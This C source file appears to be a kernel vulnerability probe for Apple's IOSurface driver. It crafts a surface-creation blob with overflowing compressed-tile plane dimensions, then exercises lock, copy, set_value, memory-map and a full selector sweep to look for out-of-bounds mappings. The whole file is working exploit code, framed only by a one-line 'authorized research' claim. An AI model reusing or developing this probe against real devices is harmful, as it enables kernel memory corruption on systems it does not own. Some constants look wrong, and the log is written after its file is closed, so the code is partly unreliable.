/*
 * IOSurface Same-Connection Handler Probe
 * =========================================
 *
 * Creates the overflow surface on the SAME IOKit connection used for
 * subsequent operations. IOSurfaceRootUserClient tracks surfaces per-client,
 * so operations on a surface MUST come from its owning connection.
 *
 * We build the creation dict as raw OSUnserializeBinary and send it via
 * IOConnectCallMethod selector 0 (s_create_surface).
 *
 * Build:
 *   clang -O2 -framework IOKit -framework CoreFoundation -framework IOSurface \
 *         -o iosurface_same_conn_probe iosurface_same_conn_probe.c
 *
 * Authorized security research on owned devices.
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>

static FILE *g_log = NULL;

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

/* ---- OSUnserializeBinary blob builder ---- */

typedef struct { uint8_t *buf; size_t len, cap; } Blob;

static void b_init(Blob *b, size_t c) { b->buf = malloc(c); b->len = 0; b->cap = c; }
static void b_free(Blob *b) { free(b->buf); b->buf = NULL; }

static void b_ensure(Blob *b, size_t n) {
    while (b->len + n > b->cap) { b->cap *= 2; b->buf = realloc(b->buf, b->cap); }
}

static void b_u32(Blob *b, uint32_t v) { b_ensure(b, 4); memcpy(b->buf + b->len, &v, 4); b->len += 4; }
static void b_u64(Blob *b, uint64_t v) { b_ensure(b, 8); memcpy(b->buf + b->len, &v, 8); b->len += 8; }
static void b_str(Blob *b, const void *s, size_t n) {
    size_t p = (n+3)&~3u; b_ensure(b, p);
    memcpy(b->buf+b->len, s, n); if (p>n) memset(b->buf+b->len+n, 0, p-n); b->len += p;
}

#define SIG  0x000000D3
#define DICT 0x01000000
#define ARR  0x02000000
#define NUM  0x08000000
#define SYM  0x08000000
#define BOOL 0x0A000000
#define END  0x80000000

static void emit_sym(Blob *b, const char *s, int end) {
    uint32_t l = (uint32_t)strlen(s)+1;
    b_u32(b, SYM | l | (end ? END : 0));
    b_str(b, s, l);
}

static void emit_num(Blob *b, uint64_t v, uint32_t w, int end) {
    b_u32(b, NUM | w | (end ? END : 0));
    b_u64(b, v);
}

/*
 * Build the overflow surface creation dictionary as OSUnserializeBinary.
 * Returns the blob; caller frees.
 */
static void build_overflow_creation_blob(Blob *b) {
    b->len = 0;
    b_u32(b, SIG);
    /* Outer dict: 6 key-value pairs */
    b_u32(b, DICT | 6);

    emit_sym(b, "IOSurfaceWidth", 0);
    emit_num(b, 64, 4, 0);

    emit_sym(b, "IOSurfaceHeight", 0);
    emit_num(b, 64, 4, 0);

    emit_sym(b, "IOSurfaceBytesPerElement", 0);
    emit_num(b, 4, 4, 0);

    emit_sym(b, "IOSurfacePixelFormat", 0);
    emit_num(b, 0x42475241, 4, 0);  /* BGRA */

    emit_sym(b, "IOSurfaceSliceCount", 0);
    emit_num(b, 2, 4, 0);  /* Gate: >= 2 */

    /* PlaneInfo array */
    emit_sym(b, "IOSurfacePlaneInfo", 0);
    b_u32(b, ARR | 1);  /* array of 1 element */

    /* Plane dict: 7 key-value pairs (last one ends collection) */
    b_u32(b, DICT | 7);

    emit_sym(b, "IOSurfacePlaneWidth", 0);
    emit_num(b, 64, 4, 0);

    emit_sym(b, "IOSurfacePlaneHeight", 0);
    emit_num(b, 64, 4, 0);

    emit_sym(b, "IOSurfacePlaneBytesPerElement", 0);
    emit_num(b, 4, 4, 0);

    emit_sym(b, "IOSurfacePlaneWidthInCompressedTiles", 0);
    emit_num(b, 65536, 4, 0);

    emit_sym(b, "IOSurfacePlaneHeightInCompressedTiles", 0);
    emit_num(b, 65537, 4, 0);

    emit_sym(b, "IOSurfacePlaneBytesPerTileData", 0);
    emit_num(b, 1, 4, 0);

    emit_sym(b, "IOSurfacePlaneDataRegionBytesPerSlice", 0);
    emit_num(b, 65536, 8, END);  /* End collection */
}

/* Build a normal surface creation dict */
static void build_normal_creation_blob(Blob *b) {
    b->len = 0;
    b_u32(b, SIG);
    b_u32(b, DICT | 4);
    emit_sym(b, "IOSurfaceWidth", 0);
    emit_num(b, 64, 4, 0);
    emit_sym(b, "IOSurfaceHeight", 0);
    emit_num(b, 64, 4, 0);
    emit_sym(b, "IOSurfaceBytesPerElement", 0);
    emit_num(b, 4, 4, 0);
    emit_sym(b, "IOSurfacePixelFormat", 0);
    emit_num(b, 0x42475241, 4, END);
}

/*
 * Create a surface via raw IOConnectCallMethod on the given connection.
 * Returns the surface ID, or 0 on failure.
 */
static uint32_t raw_create_surface(io_connect_t conn, Blob *creation_blob) {
    uint8_t out[2048] = {0};
    size_t out_sz = sizeof(out);
    uint64_t sout[16] = {0};
    uint32_t sout_cnt = 16;

    kern_return_t kr = IOConnectCallMethod(
        conn, 0,  /* selector 0 = s_create_surface */
        NULL, 0,
        creation_blob->buf, creation_blob->len,
        sout, &sout_cnt,
        out, &out_sz);

    if (kr != KERN_SUCCESS) {
        logmsg("  s_create_surface failed: 0x%08x\n", kr);
        return 0;
    }

    /* The surface ID is typically in the struct output.
     * IOSurface returns a serialized property dict; the surface ID
     * should be extractable from it. Let's also try scalar outputs. */
    logmsg("  s_create_surface OK: sout_cnt=%u struct_out_sz=%zu\n", sout_cnt, out_sz);
    if (sout_cnt > 0) logmsg("  sout[0]=0x%llx\n", sout[0]);

    /* Parse output for surface ID: it's in the returned binary dict.
     * The returned struct is an OSUnserializeBinary blob containing
     * the surface properties including "IOSurfaceID". */
    uint32_t surface_id = 0;
    if (out_sz > 8) {
        /* Quick scan for IOSurfaceID value.
         * The returned blob has: sig + dict + sym("IOSurfaceID") + num(id) + ... */
        for (size_t i = 0; i + 16 < out_sz; i++) {
            if (memcmp(out + i, "IOSurfaceID", 11) == 0) {
                /* Found the key string. The number value follows after the
                 * padded string and its tag. */
                size_t key_start = i;
                /* Walk back to find the symbol tag */
                /* Walk forward past the string to the number */
                size_t past_str = i + 12; /* "IOSurfaceID\0" = 12 bytes, padded to 12 */
                if (past_str + 12 < out_sz) {
                    uint32_t num_tag;
                    memcpy(&num_tag, out + past_str, 4);
                    if ((num_tag & 0x7F000000) == NUM) {
                        uint64_t val;
                        memcpy(&val, out + past_str + 4, 8);
                        surface_id = (uint32_t)val;
                    }
                }
                break;
            }
        }
    }

    /* Fallback: try using IOSurfaceLookup with the first few IDs */
    if (!surface_id && sout_cnt > 0) {
        surface_id = (uint32_t)sout[0];
    }

    return surface_id;
}

static const char *sel_name(uint32_t sel) {
    static const char *names[] = {
        [0]="s_create_surface", [1]="s_release_surface", [2]="s_lock_surface",
        [3]="s_unlock_surface", [4]="s_get_surface_use_count",
        [5]="s_increment_surface_use_count", [6]="s_copy_surface",
        [7]="s_get_surface_address", [8]="s_set_surface_notify",
        [9]="s_set_value", [10]="s_get_value", [11]="s_remove_value",
        [12]="s_remove_all_values", [13]="s_copy_values",
        [22]="s_set_purgeable", [23]="s_get_purgeable_state",
        [29]="s_set_plane_cmp_type", [30]="s_get_plane_cmp_type",
        [31]="s_set_cmp_tile_data_used_of_plane",
        [32]="s_get_graphics_comm_page_address",
    };
    if (sel < sizeof(names)/sizeof(names[0]) && names[sel]) return names[sel];
    return "unknown";
}

int main(void) {
    g_log = fopen("/tmp/same_conn_probe.log", "w");

    logmsg("=== IOSurface Same-Connection Handler Probe ===\n\n");

    /* Open IOKit connection */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { logmsg("FATAL: no IOSurfaceRoot\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { logmsg("FATAL: cannot open: 0x%x\n", kr); return 1; }
    logmsg("Connection: 0x%x\n\n", conn);

    /* Create overflow surface on this connection */
    logmsg("--- Creating overflow surface via raw IOConnectCallMethod ---\n");
    Blob ob;
    b_init(&ob, 4096);
    build_overflow_creation_blob(&ob);
    logmsg("  Blob size: %zu bytes\n", ob.len);

    uint32_t ov_id = raw_create_surface(conn, &ob);
    logmsg("  Overflow surface ID: %u\n", ov_id);

    /* Create normal surface on same connection */
    logmsg("\n--- Creating normal surface ---\n");
    Blob nb;
    b_init(&nb, 1024);
    build_normal_creation_blob(&nb);
    uint32_t norm_id = raw_create_surface(conn, &nb);
    logmsg("  Normal surface ID: %u\n", norm_id);

    if (!ov_id) {
        logmsg("\nFATAL: could not determine overflow surface ID.\n");
        logmsg("Trying IOSurfaceCreate + IOSurfaceLookup approach...\n");

        /* Fallback: create via IOSurfaceCreate, get ID, then use it on this conn */
        CFMutableDictionaryRef props = CFDictionaryCreateMutable(
            NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        int v;
        v = 64; CFDictionarySetValue(props, CFSTR("IOSurfaceWidth"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        CFDictionarySetValue(props, CFSTR("IOSurfaceHeight"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 4; CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerElement"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 0x42475241; CFDictionarySetValue(props, CFSTR("IOSurfacePixelFormat"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 2; CFDictionarySetValue(props, CFSTR("IOSurfaceSliceCount"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));

        CFMutableDictionaryRef pi = CFDictionaryCreateMutable(
            NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        v = 64; CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneWidth"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneHeight"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 4; CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneBytesPerElement"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 65536; CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneWidthInCompressedTiles"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 65537; CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneHeightInCompressedTiles"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        v = 1; CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneBytesPerTileData"),
            CFNumberCreate(NULL, kCFNumberIntType, &v));
        long long fp = 65536LL;
        CFDictionarySetValue(pi, CFSTR("IOSurfacePlaneDataRegionBytesPerSlice"),
            CFNumberCreate(NULL, kCFNumberLongLongType, &fp));

        CFArrayRef planes = CFArrayCreate(NULL, (const void **)&pi, 1, &kCFTypeArrayCallBacks);
        CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), planes);

        IOSurfaceRef surf = IOSurfaceCreate(props);
        if (surf) {
            ov_id = IOSurfaceGetID(surf);
            logmsg("  IOSurfaceCreate fallback: id=%u alloc=%zu\n",
                ov_id, IOSurfaceGetAllocSize(surf));
            /* Note: This surface belongs to IOSurfaceCreate's internal connection,
             * not our conn. But s_lookup_surface (sel 16) can register it. */

            /* Try lookup to register on our connection */
            uint64_t sin[2] = { ov_id, 0 };
            uint64_t so[16] = {0};
            uint32_t so_cnt = 16;
            uint8_t struct_out[2048] = {0};
            size_t struct_out_sz = sizeof(struct_out);

            kr = IOConnectCallMethod(conn, 16, sin, 1, NULL, 0,
                                      so, &so_cnt, struct_out, &struct_out_sz);
            logmsg("  s_lookup_surface(%u): kr=0x%08x\n", ov_id, kr);
        }
        CFRelease(planes);
        CFRelease(pi);
        CFRelease(props);
    }

    if (!ov_id) {
        logmsg("FATAL: no overflow surface ID\n");
        goto done;
    }

    /* Now probe handlers with the overflow surface on this connection */
    logmsg("\n=== Probing selectors with overflow surface ID %u ===\n\n", ov_id);

    /* Phase 1: s_lock_surface (sel 2) — required before most operations */
    logmsg("--- Phase 1: s_lock_surface ---\n");
    {
        uint64_t sin[6] = { ov_id, 0 /* kIOSurfaceLockReadOnly */, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        kr = IOConnectCallMethod(conn, 2, sin, 2, NULL, 0, sout, &sout_cnt, NULL, NULL);
        logmsg("  lock(read): kr=0x%08x\n", kr);
        if (kr == 0) {
            logmsg("  *** LOCK SUCCEEDED on overflow surface! ***\n");
            /* Unlock */
            kr = IOConnectCallMethod(conn, 3, sin, 2, NULL, 0, sout, &sout_cnt, NULL, NULL);
            logmsg("  unlock: kr=0x%08x\n", kr);
        }
    }

    /* Phase 2: s_get_surface_address */
    logmsg("\n--- Phase 2: s_get_surface_address ---\n");
    {
        uint64_t sin[6] = { ov_id, 0, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        kr = IOConnectCallMethod(conn, 7, sin, 1, NULL, 0, sout, &sout_cnt, NULL, NULL);
        logmsg("  kr=0x%08x", kr);
        if (kr == 0 && sout_cnt > 0) logmsg(" addr=0x%llx", sout[0]);
        logmsg("\n");
    }

    /* Phase 3: s_copy_surface */
    logmsg("\n--- Phase 3: s_copy_surface ---\n");
    if (norm_id) {
        uint64_t sin[6] = { ov_id, norm_id, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        kr = IOConnectCallMethod(conn, 6, sin, 2, NULL, 0, sout, &sout_cnt, NULL, NULL);
        logmsg("  copy overflow->normal: kr=0x%08x\n", kr);

        sin[0] = norm_id; sin[1] = ov_id;
        kr = IOConnectCallMethod(conn, 6, sin, 2, NULL, 0, sout, &sout_cnt, NULL, NULL);
        logmsg("  copy normal->overflow: kr=0x%08x\n", kr);
    }

    /* Phase 4: s_set_cmp_tile_data_used_of_plane */
    logmsg("\n--- Phase 4: s_set_cmp_tile_data_used_of_plane ---\n");
    for (int plane = 0; plane < 2; plane++) {
        for (uint64_t val = 0; val <= 2048; val += 1024) {
            uint64_t sin[6] = { ov_id, plane, val, 0, 0, 0 };
            uint64_t sout[16] = {0};
            uint32_t sout_cnt = 16;
            kr = IOConnectCallMethod(conn, 31, sin, 3, NULL, 0, sout, &sout_cnt, NULL, NULL);
            logmsg("  plane=%d val=%llu: kr=0x%08x", plane, val, kr);
            if (kr == 0) logmsg(" *** SUCCESS ***");
            logmsg("\n");
        }
    }

    /* Phase 5: s_set_plane_cmp_type */
    logmsg("\n--- Phase 5: s_set_plane_cmp_type ---\n");
    for (int ctype = 0; ctype < 8; ctype++) {
        uint64_t sin[6] = { ov_id, 0, ctype, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        kr = IOConnectCallMethod(conn, 29, sin, 3, NULL, 0, sout, &sout_cnt, NULL, NULL);
        logmsg("  ctype=%d: kr=0x%08x", ctype, kr);
        if (kr == 0) logmsg(" *** SUCCESS ***");
        logmsg("\n");
    }

    /* Phase 6: s_set_purgeable */
    logmsg("\n--- Phase 6: s_set_purgeable ---\n");
    for (int mode = 0; mode < 4; mode++) {
        uint64_t sin[6] = { ov_id, mode, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        kr = IOConnectCallMethod(conn, 22, sin, 2, NULL, 0, sout, &sout_cnt, NULL, NULL);
        logmsg("  mode=%d: kr=0x%08x", mode, kr);
        if (kr == 0) logmsg(" *** SUCCESS old_state=%llu ***", sout[0]);
        logmsg("\n");
    }

    /* Phase 7: s_set_value with serialized blob */
    logmsg("\n--- Phase 7: s_set_value ---\n");
    {
        /* Build IOSurfaceValueArgs: surface_id(4) + field1(4) + field2(4) + serialized */
        uint8_t val_buf[256];
        memset(val_buf, 0, sizeof(val_buf));
        uint32_t *hdr = (uint32_t *)val_buf;
        hdr[0] = ov_id;
        hdr[1] = 0;
        hdr[2] = 0;

        Blob vb;
        b_init(&vb, 256);
        b_u32(&vb, SIG);
        b_u32(&vb, DICT | 1);
        emit_sym(&vb, "TestKey", 0);
        emit_num(&vb, 42, 4, END);

        memcpy(val_buf + 12, vb.buf, vb.len);
        size_t total = 12 + vb.len;

        uint8_t out_val[64] = {0};
        size_t out_val_sz = sizeof(out_val);
        kr = IOConnectCallMethod(conn, 9, NULL, 0,
                                  val_buf, total,
                                  NULL, NULL, out_val, &out_val_sz);
        logmsg("  set_value(TestKey=42): kr=0x%08x out_sz=%zu\n", kr, out_val_sz);
        if (kr == 0) logmsg("  *** SET_VALUE SUCCEEDED ***\n");
        b_free(&vb);
    }

    /* Phase 8: IOConnectMapMemory */
    logmsg("\n--- Phase 8: IOConnectMapMemory ---\n");
    for (uint32_t mt = 0; mt < 5; mt++) {
        mach_vm_address_t addr = 0;
        mach_vm_size_t size = 0;
        kr = IOConnectMapMemory64(conn, mt, mach_task_self(), &addr, &size, kIOMapAnywhere);
        logmsg("  type=%u: kr=0x%08x", mt, kr);
        if (kr == 0) {
            logmsg(" *** MAPPED addr=0x%llx size=0x%llx ***", addr, size);
            /* Check if the mapped size matches allocSize or the real (huge) size */
            if (size > 1048576)
                logmsg(" !!! LARGE MAPPING — possible OOB !!!");
            IOConnectUnmapMemory64(conn, mt, mach_task_self(), addr);
        }
        logmsg("\n");
    }

    /* Phase 9: s_get_graphics_comm_page_address */
    logmsg("\n--- Phase 9: s_get_graphics_comm_page_address ---\n");
    {
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        uint8_t struct_out[64] = {0};
        size_t struct_out_sz = sizeof(struct_out);
        kr = IOConnectCallMethod(conn, 32, NULL, 0, NULL, 0,
                                  sout, &sout_cnt, struct_out, &struct_out_sz);
        logmsg("  kr=0x%08x\n", kr);
        if (kr == 0) {
            for (uint32_t j = 0; j < sout_cnt && j < 4; j++)
                logmsg("  sout[%u]=0x%016llx\n", j, sout[j]);
        }
    }

    /* Phase 10: Broad sweep of all selectors 0-63 */
    logmsg("\n--- Phase 10: Broad selector sweep (0-63) with overflow ID ---\n");
    for (uint32_t sel = 0; sel < 64; sel++) {
        if (sel == 0 || sel == 1) continue;  /* skip create/release */

        uint64_t sin[6] = { ov_id, 0, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        uint8_t struct_out[256] = {0};
        size_t struct_out_sz = sizeof(struct_out);

        kr = IOConnectCallMethod(conn, sel, sin, 1, NULL, 0,
                                  sout, &sout_cnt, struct_out, &struct_out_sz);
        if (kr != 0xe00002c2 && kr != 0xe00002bc) {
            /* Not BAD_ARG and not unsupported — interesting! */
            logmsg("  sel %2u %-35s kr=0x%08x <<<", sel, sel_name(sel), kr);
            if (kr == 0) logmsg(" SUCCESS sout[0]=0x%llx", sout[0]);
            logmsg("\n");
        }
    }

done:
    b_free(&ob);
    b_free(&nb);
    IOServiceClose(conn);
    if (g_log) fclose(g_log);

    logmsg("\n=== Probe complete ===\n");
    return 0;
}
